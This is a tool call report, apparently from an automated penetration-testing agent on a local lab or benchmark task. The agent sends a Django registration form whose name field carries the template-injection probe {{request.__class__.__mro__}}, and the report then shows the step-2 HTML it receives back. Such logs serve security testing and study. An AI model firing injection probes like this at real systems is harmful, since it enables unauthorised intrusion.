# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Call ID**: 3ELNH62CG0GMEvUfpi8NJu18fQv

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=pbM7GAwHl1lMJsoYf4KhT98Wxp27Jpbf'
https: auto
keyword: csrfmiddlewaretoken
method: POST
packet: |-
    POST /accounts/register/step1/ HTTP/1.1
    Host: 127.0.0.1:32790
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Cookie: csrftoken=pbM7GAwHl1lMJsoYf4KhT98Wxp27Jpbf
    Content-Type: application/x-www-form-urlencoded
    Content-Length: 198

    csrfmiddlewaretoken=lzFJHMN2ZvHOUGYIiDmcWBHfnFYguJIVAAhGdc9zamSqtYcwnxWjFAF1KUQd3YJ0&name={{request.__class__.__mro__}}&password=SecurePass123!
redirect-times: 1
regexp-match: csrfmiddlewaretoken|Step 2|sessionid
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32790/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32790/accounts/register/step1/ (https=false)
[info] redirect #1 [302] -> /accounts/register/step2/
[info] request packet (299 bytes):
GET /accounts/register/step2/ HTTP/1.1
Host: 127.0.0.1:32790
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Referer: //127.0.0.1:32790/accounts/register/step1/
Cookie: sessionid=1ydi5hf745qaoh7dy673m3zzjy6whfp3


[info] remote 127.0.0.1:32790 is open
[info] dns: 85ns, connect: 185.023µs, server: 13.217584ms, total: 14.600206ms
[info] response: HTTP/1.1 200 OK (body size: 2021)
[info] request packet [size:299] saved to /home/djx/yakit-projects/temp/http-request-320375597.txt
[info] response packet [size:2454] saved to /home/djx/yakit-projects/temp/http-response-699540119.txt
[info] 1 redirects recorded, saved to /home/djx/yakit-projects/temp/http-redirect-logs-3863759327.txt
[info] response packet (2454 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 07:36:38 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  csrftoken=MpEaYjK1l9n8Qot65MSUDpSGcvw5Gd7W; expires=Thu, 27 May 2027 07:36:38 GMT; Max-Age=31449600; Path=/; SameSite=Lax
Content-Length: 2021

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Register - Step 2</title>
    <!-- Bootstrap CSS -->
    <link href="/static/css/bootstrap.min.css" rel="stylesheet">
    <style>
        input {
          width: 100%;
        }
        .gallery {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 20px;
            margin-top: 20px;
        }
        .gallery-item {
            border: 1px solid #ccc;
            padding: 10px;
            text-align: center;
        }
        .gallery-item img {
            max-width: 100%;
            height: auto;
        }
    </style>
    
    
</head>
<body>
        
    
<nav class="navbar navbar-dark bg-dark">
    <a class="navbar-brand" href="#">Art Gallery</a>
    <button class="navbar-toggler" type="button" data-toggle="collapse" data-target="#navbarsExample01" aria-controls="navbarsExample01" aria-expanded="false" aria-label="Toggle navigation">
    <span class="navbar-toggler-icon"></span>
    </button>
</nav>
<div class="container mt-5">
    <div class="row justify-content-center">
        <div class="col-md-6">
            <h2>Step 2: Enter your Email</h2>
            <form method="post">
                <input type="hidden" name="csrfmiddlewaretoken" value="a4KnbU77LwMThyTYLZUfyqvLhcaPUPY4MjenZ3HYWvZRXMcUGBCZ1FdhjxwKqSVQ">
                <div class="form-group">
                    <label for="id_email">Email:</label>
                    <input type="email" name="email" maxlength="320" required id="id_email">
                </div>
                <button type="submit" class="btn btn-primary">Next</button>
            </form>
        </div>
    </div>    
</div>


    <!-- Bootstrap JS and dependencies -->
    <script src="/static/js/jquery-3.5.1.slim.min.js"></script>
    <script src="/static/js/popper.min.js"></script>
    <script src="/static/js/bootstrap.min.js"></script>
</body>
</html>

[info] searching keyword pattern: csrfmiddlewaretoken
[info] keyword match:
  55 |         <div class="col-md-6">
  56 |             <h2>Step 2: Enter your Email</h2>
  57 |             <form method="post">
  58 >                 <input type="hidden" name="csrfmiddlewaretoken" value="a4KnbU77LwMThyTYLZUfyqvLhcaPUPY4MjenZ3HYWvZRXMcUGBCZ1FdhjxwKqSVQ">
                                                   ^~~~~~~~~~~~~~~~~~~~                                                                         
  59 |                 <div class="form-group">
  60 |                     <label for="id_email">Email:</label>
  61 |                     <input type="email" name="email" maxlength="320" required id="id_email">

[info] searching regexp pattern: csrfmiddlewaretoken|Step 2|sessionid
[info] regexp match:
  15 | <head>
  16 |     <meta charset="UTF-8">
  17 |     <meta name="viewport" content="width=device-width, initial-scale=1.0">
  18 >     <title>Register - Step 2</title>
                              ^~~~~~~      
  19 |     <!-- Bootstrap CSS -->
  20 |     <link href="/static/css/bootstrap.min.css" rel="stylesheet">
  21 |     <style>

[info] regexp match:
  53 | <div class="container mt-5">
  54 |     <div class="row justify-content-center">
  55 |         <div class="col-md-6">
  56 >             <h2>Step 2: Enter your Email</h2>
                        ^~~~~~~                     
  57 |             <form method="post">
  58 |                 <input type="hidden" name="csrfmiddlewaretoken" value="a4KnbU77LwMThyTYLZUfyqvLhcaPUPY4MjenZ3HYWvZRXMcUGBCZ1FdhjxwKqSVQ">
  59 |                 <div class="form-group">

[info] regexp match:
  55 |         <div class="col-md-6">
  56 |             <h2>Step 2: Enter your Email</h2>
  57 |             <form method="post">
  58 >                 <input type="hidden" name="csrfmiddlewaretoken" value="a4KnbU77LwMThyTYLZUfyqvLhcaPUPY4MjenZ3HYWvZRXMcUGBCZ1FdhjxwKqSVQ">
                                                   ^~~~~~~~~~~~~~~~~~~~                                                                         
  59 |                 <div class="form-group">
  60 |                     <label for="id_email">Email:</label>
  61 |                     <input type="email" name="email" maxlength="320" required id="id_email">

``````````

## STDERR

(empty)
